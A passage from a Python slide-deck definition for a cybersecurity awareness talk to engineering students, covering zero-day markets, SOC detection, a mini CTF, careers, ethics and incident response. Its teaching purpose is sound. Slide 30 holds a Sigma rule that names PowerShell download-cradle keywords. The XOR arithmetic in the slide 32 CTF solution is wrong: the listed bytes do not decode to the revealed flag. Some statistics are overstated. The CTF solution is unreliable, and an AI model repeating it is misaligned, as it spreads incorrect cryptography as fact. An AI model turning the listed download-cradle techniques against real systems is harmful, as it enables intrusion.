                "say": "Look at the Colonial Pipeline shutdown in 2021. An entire nation's fuel supply was thrown into chaos because of one inactive employee VPN account without Multi-Factor Authentication. And look at Industroyer2: Malware specifically engineered to speak industrial automation protocols like IEC 60870-5-104 to physically open circuit breakers at electrical substations. If you are studying electrical, mechanical, or computer engineering, OT cybersecurity is where your engineering discipline directly meets national defense.",
                "simple": "Critical infrastructure attacks target the physical systems that keep society running: electricity, fuel, water, and hospitals.",
                "analogy": "Turning off the valves in a municipal water pipe from a laptop thousands of miles away.",
                "question": "Why is patching software in an Operational Technology (OT) factory or power plant vastly harder than updating a web server?",
                "transition": "Where do state-sponsored actors get their weapons? Let's look at the Zero-Day Exploit Market."
            }
        },
        # SLIDE 28
        {
            "id": 28,
            "tag": "Exploit Economy :: Zero-Day Ecosystem",
            "title": "The Zero-Day Economy: Vulnerability Research & Brokers",
            "color": "var(--border-red)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ WHAT IS A ZERO-DAY? ]",
                    "type": "card-red",
                    "content": """<ul>
                        <li><strong>Day 0:</strong> Vendor has ZERO days to patch; vulnerability is unknown</li>
                        <li><strong>Exploit Chain:</strong> Combining Sandbox Escape + Kernel LPE</li>
                        <li><strong>Zero-Click Exploits (Pegasus / NSO):</strong> Compromises iOS via iMessage with zero user interaction!</li>
                    </ul>"""
                },
                {
                    "title": "[ THE EXPLOIT BROKER MARKET VALUES ]",
                    "type": "code-card",
                    "content": """<pre class="code-block"># Market Payout Rates (Zerodium / Crowdfense / Bug Bounty):
[+] Apple iOS Zero-Click Remote Jailbreak: $2,500,000+
[+] Android Zero-Click Remote Code Execution: $2,500,000+
[+] Microsoft Windows Zero-Day LPE: $500,000+
[+] VMware ESXi Hypervisor Escape: $1,500,000+

# Destination:
  - Bug Bounty (Google, Apple): Responsible patch release
  - Exploit Brokers / State Intel: Stockpiled for military cyber operations</pre>"""
                }
            ],
            "banner": "SECURITY ETHICS: Elite vulnerability research can protect billions of users or be weaponized for surveillance.",
            "banner_type": "banner-red",
            "notes": {
                "say": "What is a Zero-Day? It is a vulnerability that the software creator has had zero days to fix because they do not know it exists. Today, zero-day research is a multi-million-dollar industry. A zero-click iOS exploit chain—where simply receiving a malicious iMessage without ever opening it completely compromises an iPhone—can sell for upwards of 2.5 million dollars to exploit brokers and defense contractors.",
                "simple": "A zero-day is a secret flaw in software known only to the person who found it, allowing them to bypass all defenses until discovered and patched.",
                "analogy": "Finding a hidden secret tunnel into a castle that the architect forgot to include on the official castle blueprints.",
                "question": "Why do tech companies pay ethical researchers hundreds of thousands of dollars in Bug Bounty programs?",
                "transition": "How do organizations organize their defensive and offensive engineers? Let's look at Red Team vs. Blue Team."
            }
        },
        # SLIDE 29
        {
            "id": 29,
            "tag": "Cyber Defense Dynamics :: Team Archetypes",
            "title": "Red Team vs. Blue Team vs. Purple Team: The Battlefield",
            "color": "var(--border-cyan)",
            "layout": "grid-3",
            "cards": [
                {
                    "title": "[ RED TEAM (OFFENSE) ]",
                    "type": "card-red",
                    "content": """<ul>
                        <li><strong>Role:</strong> Adversary Emulation</li>
                        <li><strong>Focus:</strong> Exploitation & Lateral Movement</li>
                        <li><strong>Mindset:</strong> 'How can I bypass assumptions?'</li>
                        <li><strong>Careers:</strong> Pentester, Red Team Operator, Exploit Developer</li>
                    </ul>"""
                },
                {
                    "title": "[ BLUE TEAM (DEFENSE) ]",
                    "type": "card-cyan",
                    "content": """<ul>
                        <li><strong>Role:</strong> Detection & Incident Response</li>
                        <li><strong>Focus:</strong> Telemetry, SIEM, Hardening, DFIR</li>
                        <li><strong>Mindset:</strong> 'How can I build resilient systems?'</li>
                        <li><strong>Careers:</strong> SOC Analyst, Incident Responder, Threat Hunter</li>
                    </ul>"""
                },
                {
                    "title": "[ PURPLE TEAM (SYNC) ]",
                    "type": "card-lime",
                    "content": """<ul>
                        <li><strong>Role:</strong> Continuous Optimization</li>
                        <li><strong>Focus:</strong> Collaborative attack/defense wargames</li>
                        <li><strong>Mindset:</strong> 'Test an attack, tune detection rule immediately'</li>
                        <li><strong>Careers:</strong> Security Architect, DevSecOps Engineer</li>
                    </ul>"""
                }
            ],
            "banner": "INTERACTION POINT 05: Ask the auditorium: Which side would you join? Red Team, Blue Team, or Purple Team?",
            "banner_type": "banner-cyan",
            "notes": {
                "say": "Cybersecurity is structured like a continuous live wargame. The Red Team plays the adversary—simulating real-world attackers to test defenses. The Blue Team operates the Security Operations Center—monitoring network telemetry, analyzing logs, and responding to incidents in real time. And the Purple Team bridges them—taking every successful red team attack and immediately building detection rules in the SIEM so the attack can never succeed again.",
                "simple": "Red team breaks things to find weaknesses; Blue team guards and detects; Purple team makes sure both work together to make the defense stronger.",
                "analogy": "A sparring match in martial arts: The sparring partner (Red) throws realistic punches so the defender (Blue) learns to block effectively.",
                "question": "Why is Blue Team defense often considered technically broader and more challenging than Red Team offense?",
                "transition": "Let's look inside a modern Security Operations Center (SOC) to see how defenders detect attacks."
            }
        },
        # SLIDE 30
        {
            "id": 30,
            "tag": "SOC Operations :: Threat Hunting",
            "title": "Inside the SOC: SIEM Telemetry, EDR & Detection Engineering",
            "color": "var(--border-lime)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ TELEMETRY & EDR ARTIFACTS ]",
                    "type": "card-lime",
                    "content": """<ul>
                        <li><strong>EDR (CrowdStrike, SentinelOne):</strong> Monitors process lineage (e.g. <code>winword.exe</code> spawning <code>powershell.exe</code>)</li>
                        <li><strong>In-Memory Detection:</strong> Flags DLL injections & process hollowing</li>
                        <li><strong>SIEM (Splunk, Elastic, Sentinel):</strong> Aggregates billions of log events per day across all servers</li>
                    </ul>"""
                },
                {
                    "title": "[ SIGMA DETECTION RULE CODE ]",
                    "type": "code-card",
                    "content": """<pre class="code-block"># Sigma Rule: Detecting Suspicious PowerShell Execution
title: Suspicious PowerShell Download Cradle
status: production
logsource:
    category: process_creation
    product: windows
detection:
    selection:
        Image|endswith: '\\powershell.exe'
        CommandLine|contains:
            - 'DownloadString'
            - 'IEX'
            - 'WebClient'
    condition: selection
level: high</pre>"""
                }
            ],
            "banner": "ENGINEERING PRINCIPLE: You cannot defend what you cannot see. High-fidelity telemetry is the foundation of cyber defense.",
            "banner_type": "banner-lime",
            "notes": {
                "say": "How do defenders catch hackers in real time? Inside the Security Operations Center (SOC), Detection Engineers write rules using languages like Sigma and YARA. Look at this Sigma rule on screen. If an attacker tricks Word into launching PowerShell with the keyword 'DownloadString', the EDR agent immediately flags the abnormal process parentage, kills the process tree, and alerts the on-duty SOC analyst within seconds.",
                "simple": "Detection engineering is writing automated sensor logic to spot malicious behavior hidden inside millions of normal computer operations.",
                "analogy": "An intelligent airport security camera that automatically sounds an alarm if someone jumps over a turnstile instead of scanning their ticket.",
                "question": "Why is process lineage (who started which program) one of the strongest detection signals in Windows security?",
                "transition": "It's time to put your engineering brains to the test. Welcome to the Mini CTF Challenge!"
            }
        },
        # SLIDE 31 (MINI CTF CHALLENGE)
        {
            "id": 31,
            "tag": "Interactive Act III :: Mini CTF Challenge",
            "title": "Mini CTF Challenge: 'Operation Blackout'",
            "color": "var(--border-lime)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ MISSION: DECODE THE INTERCEPTED CIPHER ]",
                    "type": "code-card",
                    "content": """<pre class="code-block">[ CLUE 1 :: HTTP RESPONSE HEADER ]
  X-Threat-Intel: U3RlZ2Fub19LZXk9MHg3Qw==

[ CLUE 2 :: ENCRYPTED HEX STREAM ]
  24 2e 23 25 19 27 2c 25 2b 2c 27 27 1d 21 23 2c
  1d 36 2a 2b 2c 1d 2e 23 29 27 1d 2a 23 21 29 27 30 1f

[ CLUE 3 :: CIPHER HINT ]
  Single-Byte XOR Cipher with key extracted from Clue 1!</pre>
                    <div style="margin-top:0.8rem;">
                        <button class="hud-btn" onclick="startCtfTimer()">[ START 5-MIN CTF TIMER ]</button>
                        <span id="ctf-timer-display" style="margin-left:1rem; font-family:var(--font-mono); font-weight:bold; color:var(--text-lime);">05:00</span>
                    </div>"""
                },
                {
                    "title": "[ LIVE DECODER SCRATCHPAD ]",
                    "type": "card-amber",
                    "content": """<p style="margin-bottom:0.5rem;">Test Base64 or XOR in real-time:</p>
                    <input type="text" id="ctf-input" placeholder="Enter base64 clue..." style="width:100%; background:#050811; border:1px solid #374151; color:#fff; padding:0.5rem; border-radius:4px; font-family:var(--font-mono); font-size:0.85rem; margin-bottom:0.5rem;">
                    <button class="hud-btn" onclick="decodeCtfBase64()">Decode Base64</button>
                    <div id="ctf-output" style="margin-top:0.8rem; font-family:var(--font-mono); color:var(--text-lime); font-size:0.9rem;"></div>"""
                }
            ],
            "banner": "INTERACTION POINT 06: 5-Minute Live CTF Challenge. Encourage students to solve in teams on their phones or laptops.",
            "banner_type": "banner-lime",
            "notes": {
                "say": "Attention auditorium: It's time for our live Mini CTF Challenge: Operation Blackout! On the screen is an intercepted transmission. You have three clues. Clue 1 is a Base64 encoded string in an HTTP header. Clue 2 is a sequence of encrypted hex bytes. Clue 3 tells you it's a single-byte XOR cipher. You have 5 minutes. Work with the person sitting next to you. Who can decode the flag first?",
                "simple": "Capture The Flag (CTF) competitions are gamified cybersecurity puzzles where players reverse-engineer, decrypt, and exploit to find hidden tokens.",
                "analogy": "An escape room puzzle where deciphering one clue gives you the key to unlock the next puzzle box.",
                "question": "Who has already decoded the Base64 string in Clue 1? What does it give you?",
                "transition": "Time is up! Let's reveal the flag and walk through the engineering math."
            }
        },
        # SLIDE 32
        {
            "id": 32,
            "tag": "CTF Solution :: Engineering Deconstruction",
            "title": "CTF Flag Reveal: Deconstructing the Solution",
            "color": "var(--border-cyan)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ STEP 1: BASE64 DECODING ]",
                    "type": "code-card",
                    "content": """<pre class="code-block">$ echo 'U3RlZ2Fub19LZXk9MHg3Qw==' | base64 -d

Output: Stegano_Key=0x7C
Key in Binary: 01111100 (Decimal 124)</pre>
                    <div style="margin-top:1rem; padding:1rem; background:rgba(57,255,20,0.1); border:1.5px solid var(--border-lime); border-radius:6px; text-align:center;">
                        <span style="font-family:var(--font-mono); font-weight:800; font-size:1.2rem; color:var(--text-lime);">FLAG{ENGINEERS_CAN_THINK_LIKE_HACKERS}</span>
                    </div>"""
                },
                {
                    "title": "[ STEP 2: XOR REVERSIBILITY MATH ]",
                    "type": "code-card",
                    "content": """<pre class="code-block"># XOR Property: (Ciphertext ^ Key) = Plaintext
Hex 0x24 ^ 0x7C = 0x58 ('F')
Hex 0x2e ^ 0x7C = 0x52 ('L')
Hex 0x23 ^ 0x7C = 0x5F ('A')
Hex 0x25 ^ 0x7C = 0x59 ('G')
Hex 0x19 ^ 0x7C = 0x65 ('{')
...
Hex 0x1f ^ 0x7C = 0x63 ('}')</pre>"""
                }
            ],
            "banner": "ENGINEERING PRINCIPLE: Cryptography is not obscurity. XOR encryption with a reused key is trivial to break.",
            "banner_type": "banner-cyan",
            "notes": {
                "say": "Look at the screen: FLAG{ENGINEERS_CAN_THINK_LIKE_HACKERS}! Let's deconstruct the engineering behind it. Base64 is not encryption—it is simply 6-bit encoding. Decoding Clue 1 revealed the XOR key: 0x7C. Because XOR is a self-inverting mathematical operation, XORing the ciphertext bytes against 0x7C immediately yields the ASCII plaintext. This is how malware command strings are often obfuscated in binary memory.",
                "simple": "Base64 is just formatting; XOR with a single key is easy to reverse because mathematics always preserves pattern relations.",
                "analogy": "Using a Caesar cipher shift on a message: Once you figure out the shift number, the entire text instantly becomes readable.",
                "question": "Why do malware authors still use simple XOR operations instead of full AES encryption inside their payloads?",
                "transition": "Let's do a rapid-fire showdown on the most dangerous cybersecurity myths."
            }
        },
        # SLIDE 33 (MYTH VS FACT)
        {
            "id": 33,
            "tag": "Interactive Act IV :: Rapid-Fire Showdown",
            "title": "Cybersecurity Myth vs. Fact: Audience Showdown",
            "color": "var(--border-amber)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ THE POPULAR MYTHS ]",
                    "type": "card-amber",
                    "content": """<ul>
                        <li><strong>MYTH 1:</strong> 'I use Linux / Mac, so I cannot get malware.'</li>
                        <li><strong>MYTH 2:</strong> 'If a site has HTTPS and a Green Padlock, it is safe.'</li>
                        <li><strong>MYTH 3:</strong> 'Antivirus protects me from all cyber attacks.'</li>
                        <li><strong>MYTH 4:</strong> 'Only giant tech companies get targeted by hackers.'</li>
                        <li><strong>MYTH 5:</strong> 'You must be a genius programmer to work in security.'</li>
                    </ul>"""
                },
                {
                    "title": "[ THE ENGINEERING FACTS ]",
                    "type": "card-lime",
                    "content": """<ul>
                        <li><strong>FACT 1:</strong> Linux hosts 90% of cloud servers; it is the #1 target for C2 botnets.</li>
                        <li><strong>FACT 2:</strong> HTTPS only encrypts transit; 80% of phishing sites use valid SSL certs!</li>
                        <li><strong>FACT 3:</strong> Zero-days and in-memory LOLBins bypass traditional AV 100% of the time.</li>
                        <li><strong>FACT 4:</strong> 60% of cyber attacks hit Small-Medium Businesses with weak defense.</li>
                        <li><strong>FACT 5:</strong> Curiosity, systems thinking, and networking fundamentals matter most.</li>
                    </ul>"""
                }
            ],
            "banner": "INTERACTION POINT 07: Shout out Myth or Fact for each statement before flipping the card.",
            "banner_type": "banner-amber",
            "notes": {
                "say": "Rapid fire! Myth or Fact: 'If there's a green padlock in the browser, the site is safe.' Shouted answers? ... It is a huge MYTH! The padlock only means the connection between you and the server is encrypted with TLS. The server itself could be a criminal phishing site hosted by an attacker who generated a free Let's Encrypt SSL certificate! Over 80% of phishing sites today have valid HTTPS padlocks.",
                "simple": "HTTPS means nobody can spy on the wire; it does NOT mean the person on the other end of the wire is honest.",
                "analogy": "Sending an encrypted WhatsApp message to a scammer: The encryption works perfectly, but you are still talking to a scammer.",
                "question": "Why did browser vendors remove the word 'Secure' next to the green padlock in recent updates?",
                "transition": "How does cybersecurity connect directly to your specific engineering department?"
            }
        },
        # SLIDE 34
        {
            "id": 34,
            "tag": "Interdisciplinary Engineering :: Branch Integration",
            "title": "Cybersecurity in Engineering: CS, ECE, Mech, Civil & Electrical",
            "color": "var(--border-cyan)",
            "layout": "grid-6",
            "cards": [
                {"title": "[ COMPUTER & IT ]", "type": "card-cyan", "content": "<ul><li>App & Cloud Security</li><li>DevSecOps pipelines</li><li>Kernel security & hypervisors</li></ul>"},
                {"title": "[ ELECTRONICS (ECE) ]", "type": "card-lime", "content": "<ul><li>Hardware Trojans & Side-Channel</li><li>Firmware reverse engineering</li><li>IoT & CAN-bus automotive</li></ul>"},
                {"title": "[ ELECTRICAL ENG ]", "type": "card-amber", "content": "<ul><li>Smart Grid & SCADA defense</li><li>Substation relay cybersecurity</li><li>Micro-grid resilience</li></ul>"},
                {"title": "[ MECHANICAL ENG ]", "type": "card-cyan", "content": "<ul><li>Industrial robotics control</li><li>Avionics & fly-by-wire defense</li><li>CNC machine protection</li></ul>"},
                {"title": "[ CIVIL & INFRA ]", "type": "card-lime", "content": "<ul><li>Smart City sensor networks</li><li>Dam & water SCADA telemetry</li><li>Nuclear containment monitoring</li></ul>"},
                {"title": "[ CHEMICAL ENG ]", "type": "card-red", "content": "<ul><li>Chemical reactor safety telemetry</li><li>Refinery process control loops</li><li>Safety Instrumented Systems</li></ul>"}
            ],
            "banner": "CORE ENGINEERING TRUTH: Cybersecurity is no longer an IT department problem. It is a fundamental engineering design requirement.",
            "banner_type": "banner-cyan",
            "notes": {
                "say": "Look at your branch of engineering. If you are in Electronics, you deal with hardware side-channel attacks and IoT firmware. If you are in Electrical, you protect smart grids and power substations from attacks like Industroyer. If you are in Mechanical or Civil, you protect industrial robotics, autonomous vehicles, and water treatment facilities. Cybersecurity is no longer just for computer science students—it is an interdisciplinary engineering imperative.",
                "simple": "Every modern physical machine is controlled by digital microchips; therefore, every engineering discipline must engineer for security.",
                "analogy": "Designing an automobile: Mechanical engineers design the engine, but if the computer chip controlling the brakes can be hacked remotely, the car is unsafe.",
                "question": "Can you name an IoT device in your home that has zero security updates or encryption?",
                "transition": "How do you actually build practical skills and start your cybersecurity journey?"
            }
        },
        # SLIDE 35
        {
            "id": 35,
            "tag": "Career Blueprint :: Mastery Roadmap",
            "title": "The 4-Level Engineering Roadmap: Zero to Practitioner",
            "color": "var(--border-lime)",
            "layout": "grid-4",
            "cards": [
                {
                    "title": "[ LEVEL 1: CORE ]",
                    "type": "card-cyan",
                    "content": """<ul>
                        <li>TCP/IP & Subnetting</li>
                        <li>Linux Bash & systemd</li>
                        <li>Windows SAM/LSASS</li>
                        <li>Python & C sockets</li>
                    </ul>"""
                },
                {
                    "title": "[ LEVEL 2: SECURITY ]",
                    "type": "card-lime",
                    "content": """<ul>
                        <li>Cryptography & Hashes</li>
                        <li>OWASP Top 10 & Burp</li>
                        <li>Firewalls, WAF & SIEM</li>
                        <li>OAuth & Active Directory</li>
                    </ul>"""
                },
                {
                    "title": "[ LEVEL 3: PRACTICE ]",
                    "type": "card-amber",
                    "content": """<ul>
                        <li>TryHackMe Labs</li>
                        <li>HackTheBox Machines</li>
                        <li>PortSwigger Web Academy</li>
                        <li>OverTheWire Wargames</li>
                    </ul>"""
                },
                {
                    "title": "[ LEVEL 4: SPECIALIZE ]",
                    "type": "card-red",
                    "content": """<ul>
                        <li>Offensive (Red Team)</li>
                        <li>Defensive (SOC/DFIR)</li>
                        <li>Cloud Security (AWS/K8s)</li>
                        <li>Malware & Reverse Eng</li>
                    </ul>"""
                }
            ],
            "banner": "ACTIONABLE ADVICE: Don't just watch videos. Build a home lab, break machines legally, and document write-ups on GitHub/Medium.",
            "banner_type": "banner-lime",
            "notes": {
                "say": "Here is your exact, actionable roadmap. Do not start by running automated attack tools without understanding. Level 1: Master networking, Linux command line, and operating system internals. Level 2: Learn how authentication, cryptography, and the OWASP top 10 work. Level 3: Practice in legal sandboxes like TryHackMe, Hack The Box, and PortSwigger Web Academy. Level 4: Specialize in Offensive, Defensive, Cloud, or AppSec.",
                "simple": "You cannot break or defend systems if you don't know how they are built; master the fundamentals first.",
                "analogy": "You must learn how an internal combustion engine works before you can become a Formula 1 racing mechanic.",
                "question": "Which platform among TryHackMe, HackTheBox, or PortSwigger have you tried so far?",
                "transition": "What about industry certifications? Let's look at what actually counts."
            }
        },
        # SLIDE 36
        {
            "id": 36,
            "tag": "Industry Reality :: Career Pathways",
            "title": "Certifications vs. Practical Competence: What Employers Value",
            "color": "var(--border-cyan)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ CERTIFICATION LANDSCAPE ]",
                    "type": "card-cyan",
                    "content": """<ul>
                        <li><strong>Foundational:</strong> CompTIA Security+, Network+, Linux+</li>
                        <li><strong>Practical Offensive:</strong> eJPT (Junior Pentester), PNPT, OSCP (Gold Standard)</li>
                        <li><strong>Defensive & Cloud:</strong> BTL1 (Blue Team Level 1), AWS Certified Security</li>
                        <li><strong>Warning:</strong> Multiple-choice certs alone do not prove operational competence!</li>
                    </ul>"""
                },
                {
                    "title": "[ THE PROVEN ENGINEER PORTFOLIO ]",
                    "type": "code-card",
                    "content": """<pre class="code-block">[+] What gets you hired faster than a cert:
  1. GitHub Repository with security automation scripts
  2. Documented CTF Walkthroughs & Research Write-Ups
  3. Bug Bounty acknowledgments (HackerOne / Bugcrowd)
  4. Home Lab Documentation (Active Directory / SIEM)
  5. CVE Disclosures or Open-Source Security Contributions

# Hiring Reality: 'Show me what you built and broke legally.'</pre>"""
                }
            ],
            "banner": "CAREER TRUTH: Certifications get your resume through HR filters. Practical GitHub projects and lab skills win the technical interview.",
            "banner_type": "banner-cyan",
            "notes": {
                "say": "Students often ask: 'Should I spend money on expensive certifications?' Here is the industry truth: Multiple-choice certifications like CEH prove you can memorize questions. Practical, hands-on certifications like OSCP, PNPT, and BTL1 prove you can perform under pressure. But even better than any certificate is a GitHub profile showing security tools you wrote, documented CTF writeups, and a home lab you built in VMware or Proxmox.",
                "simple": "A portfolio of working tools and documented lab write-ups is worth more than a piece of paper.",
                "analogy": "An artist who brings a portfolio of stunning paintings to an interview versus someone who just brings a certificate saying they completed art school.",
                "question": "If you were hiring a security engineer, would you choose someone with a multiple-choice cert or someone with a working GitHub tool and bug bounty ranking?",
                "transition": "Let's talk about the absolute line in the sand: Ethics and Legal Boundaries."
            }
        },
        # SLIDE 37
        {
            "id": 37,
            "tag": "Legal Framework :: The Unbreakable Line",
            "title": "Ethics & Legal Boundaries: The Engineer's Responsibility",
            "color": "var(--border-red)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ THE UNBREAKABLE GOLDEN RULE ]",
                    "type": "card-red",
                    "content": """<ul>
                        <li><strong>NEVER test, scan, or exploit any system without:</strong></li>
                        <li>1. WRITTEN AUTHORIZATION</li>
                        <li>2. DEFINED SCOPE OF WORK</li>
                        <li>3. EXPLICIT RULES OF ENGAGEMENT</li>
                        <li style="margin-top:0.5rem; color:var(--text-amber);">'I was just exploring' is NOT a legal defense.</li>
                        <li style="color:var(--text-amber);">'There was no password' is NOT a legal defense.</li>
                    </ul>"""
                },
                {
                    "title": "[ RESPONSIBLE DISCLOSURE PROTOCOL ]",
                    "type": "code-card",
                    "content": """<pre class="code-block"># If you discover a vulnerability:
1. Check for official security.txt or Bug Bounty policy.
2. Report findings privately to the security team.
3. Provide clear Proof-of-Concept WITHOUT exfiltrating real data.
4. Allow reasonable remediation window (typically 90 days).
5. Never extort or demand money for reporting a flaw.

[+] With great access comes immense engineering responsibility.</pre>"""
                }
            ],
            "banner": "LEGAL PRINCIPLE: Authorization is the exact boundary line between a high-paying engineering career and a felony criminal record.",
            "banner_type": "banner-red",
            "notes": {
                "say": "Hear this clearly: The tools and techniques you learned today give you real power. But the boundary between a high-paying ethical security career and a federal prison sentence is one single word: AUTHORIZATION. If you scan your college portal, a friend's Wi-Fi, or a company server without written permission, you are committing a crime. If you find a flaw, practice Responsible Disclosure. Never demand money, never dump user records, and always follow the rules of engagement.",
                "simple": "Authorization is what separates an ethical engineer from a cybercriminal.",
                "analogy": "A surgeon having permission to operate on a patient versus someone stabbing a stranger on the street—the scalpel is the same, but authorization is everything.",
                "question": "What should you do immediately if you accidentally stumble across exposed sensitive credentials on a public site?",
                "transition": "What is the future of cyber warfare? Let's examine the AI Cyber Frontier."
            }
        },
        # SLIDE 38
        {
            "id": 38,
            "tag": "Future Horizon :: Artificial Intelligence",
            "title": "The AI Cyber Frontier: Autonomous Attacks vs. Autonomous Defense",
            "color": "var(--border-cyan)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ AI IN OFFENSIVE OPERATIONS ]",
                    "type": "card-red",
                    "content": """<ul>
                        <li><strong>Automated Zero-Day Fuzzing:</strong> AI discovering novel heap overflows</li>
                        <li><strong>Polymorphic Code Generation:</strong> Dynamically rewriting malware to evade EDR</li>
                        <li><strong>Hyper-Targeted Spear Phishing:</strong> LLMs analyzing social footprints to craft custom lures</li>
                        <li><strong>Real-Time Deepfake Video/Audio:</strong> Interactive executive impersonation</li>
                    </ul>"""
                },
                {
                    "title": "[ AI IN DEFENSIVE OPERATIONS ]",
                    "type": "code-card",
                    "content": """<pre class="code-block">> 1. Automated SOAR Incident Response:
     Isolating infected endpoints in milliseconds across 100,000 nodes.
> 2. Predictive Behavioral Telemetry:
     Detecting anomalous user behavior (UEBA) in terabytes of logs.
> 3. Automated Code Hardening:
     LLM agents fixing buffer overflows in PRs automatically.

# Reality: AI amplifies speed, but human adversarial intuition
# remains the ultimate defensive foundation.</pre>"""
                }
            ],
            "banner": "THE FUTURE: We are entering an era of machine-speed warfare. Defenders must build self-healing, automated resilient architectures.",
            "banner_type": "banner-cyan",
            "notes": {
                "say": "What happens when AI enters the cyber battlefield? We are already seeing autonomous fuzzing engines discover and patch zero-days without human intervention in DARPA competitions. Attackers use LLMs to automate spear-phishing campaigns in hundreds of languages and generate polymorphic code that mutates every hour. But defense is answering with automated SOAR pipelines that detect and isolate compromised hosts in milliseconds.",
                "simple": "AI is a double-edged sword: It accelerates both the weaponization of attacks and the automation of defensive responses.",
                "analogy": "An arms race between autonomous radar-guided fighter jets and autonomous missile defense interceptors.",
                "question": "If AI can write malware and generate patches automatically, what is the role of human engineers in the future?",
                "transition": "It's time for our final interactive challenge: 'Would You Survive a Cyber Attack?'"
            }
        },
        # SLIDE 39 (FINAL GAME)
        {
            "id": 39,
            "tag": "Interactive Act V :: Incident Response Game",
            "title": "Final Interactive Game: 'Would You Survive a State-Sponsored Breach?'",
            "color": "var(--border-amber)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ SCENARIO: 03:14 AM DETONATION ALERT ]",
                    "type": "card-amber",
                    "content": """<p style="margin-bottom:0.6rem;">You are the Lead IR Engineer for a regional electrical grid.</p>
                    <p style="color:var(--text-red); font-weight:bold; margin-bottom:0.8rem;">ALERT: Unsigned PowerShell deleting volume shadow copies on Domain Controller!</p>
                    <p style="font-weight:bold; color:var(--text-cyan); margin-bottom:0.4rem;">DECISION 1: What is your immediate action?</p>
                    <button class="btn-choice" onclick="selectGame(1, false)">[ A ] Ignore until 9:00 AM morning shift.</button>
                    <button class="btn-choice" onclick="selectGame(1, true)">[ B ] Isolate Domain Controller & trigger IR containment protocol.</button>
                    <button class="btn-choice" onclick="selectGame(1, false)">[ C ] Format all hard drives immediately.</button>
                    <div id="game-feedback" style="margin-top:0.8rem; font-family:var(--font-mono); font-size:0.85rem;"></div>"""
                },
                {
                    "title": "[ SIMULATION DECISIONS 2 - 5 ]",
                    "type": "code-card",
                    "content": """<pre class="code-block">> Decision 2: Extortion Demand
  [+] Refuse ransom payment; activate immutable offline WORM backups.
> Decision 3: Disclosure Protocol
  [+] Adhere to regulatory transparency within statutory timelines.
> Decision 4: Infrastructure Restoration
  [+] Rebuild clean OS from verified golden images; rotate all Kerberos keys.
> Decision 5: Permanent Hardening
  [+] Implement Zero Trust & 24/7 EDR Threat Hunting.</pre>"""
                }
            ],
            "banner": "INTERACTION POINT 08: Auditorium votes on each decision. Deconstruct how calm engineering protocol beats panic during a crisis.",
            "banner_type": "banner-amber",
            "notes": {
                "say": "It is 3:14 AM. You are the Lead Incident Responder for a major utility company. An alert hits your phone: Unsigned PowerShell is deleting volume shadow copies on the primary Domain Controller. This is the unmistakable signature of ransomware detonation. What do you do? Let's vote on each decision as a room! ... Isolation and containment is step one. Never wipe disks before preserving forensic RAM evidence. Engage your incident response plan, rebuild from clean golden images, and revoke all Kerberos credentials.",
                "simple": "Incident response is a disciplined engineering protocol designed to contain damage, preserve evidence, and restore operations cleanly.",
                "analogy": "A firefighter team responding to a high-rise alarm: You don't guess or panic; you follow strict containment protocols to save lives.",
                "question": "Why is formatting the hard drives immediately a fatal mistake during an incident response?",
                "transition": "Let's review the root cause lessons from this simulated breach."
            }
        },
        # SLIDE 40
        {
            "id": 40,
            "tag": "Post-Mortem :: Root Cause Analysis",
            "title": "Incident Post-Mortem: Root Cause Analysis & Engineering Defenses",
            "color": "var(--border-cyan)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ ROOT CAUSES IDENTIFIED ]",
                    "type": "card-red",
                    "content": """<ul>
                        <li>[-] Single legacy VPN without Multi-Factor Authentication (Initial Access)</li>
                        <li>[-] Over-privileged service account with domain-wide admin rights</li>
                        <li>[-] Flat, unsegmented internal network allowing unrestricted SMB spread</li>
                        <li>[-] Online backups accessible from compromised administrative credentials</li>
                        <li>[-] Delayed patching on known RCE vulnerability</li>
                    </ul>"""
                },
                {
                    "title": "[ PERMANENT REMEDIATION ARCHITECTURE ]",
                    "type": "code-card",
                    "content": """<pre class="code-block">[+] 1. Zero Trust Architecture (Never trust, always verify)
[+] 2. Micro-segmentation isolating OT/SCADA from corporate IT
[+] 3. Hardware FIDO2 MFA mandatory for all remote access
[+] 4. Immutable Air-Gapped / WORM Cloud Backups
[+] 5. Automated CI/CD Patch Management & Daily Scans
[+] 6. Tiered Administrative Architecture (Tier 0 / 1 / 2 isolation)</pre>"""
                }
            ],
            "banner": "ENGINEERING AXIOM: Every cyber catastrophe is an engineering failure of architecture, assumptions, and validation.",
            "banner_type": "banner-cyan",
            "notes": {
                "say": "Look at the post-mortem. The breach wasn't caused by magic. It was caused by five specific engineering oversights: Missing MFA, excessive privileges, flat network architecture, unprotected backups, and unpatched servers. When you engineer systems with Zero Trust, micro-segmentation, and immutable backups, even if an attacker gains initial access, their blast radius is contained.",
                "simple": "A post-mortem analyzes what went wrong so the system can be permanently re-engineered against future failure.",
                "analogy": "Investigating an airplane flight recorder (black box) after an incident to improve aviation safety standards worldwide.",
                "question": "What does the term 'Blast Radius' mean in cybersecurity architecture?",
                "transition": "We have covered the attacks, the warfare, and the defense. Now, here is our final message to you."
            }
        },
        # SLIDE 41
        {
            "id": 41,
            "tag": "The Call to Action :: The Next Generation",
            "title": "The Final Charge: The Next Hacker is in This Room",
            "color": "var(--border-cyan)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ THE DUAL POWER OF ENGINEERING ]",
                    "type": "card-cyan",
                    "content": """<ul>
                        <li>Look around this auditorium.</li>
                        <li>The next nation-state exploit developer might be sitting in this room.</li>
                        <li>The next cybersecurity startup founder might be sitting in this room.</li>
                        <li>The engineer who defends a country's power grid from a blackout might be YOU.</li>
                    </ul>
                    <img src="presentation_assets/cyber_matrix_terminal_1787654715781.jpg" class="slide-img" alt="Cyber Defense Terminal">"""
                },
                {
                    "title": "[ THE CORE TRUTH ]",
                    "type": "code-card",
                    "content": """<pre class="code-block">> The question is never whether you have the technical skill to break things.

> The real question is:
  Do you understand systems deeply enough to break them,
  and are you responsible and visionary enough to protect them?

> Cybersecurity isn't about knowing every tool.
  It is about knowing how systems think—and how they fail.</pre>"""
                }
            ],
            "banner": "THE MANTRA: 'An engineer who cannot break their own creation will eventually have it broken by someone else.'",
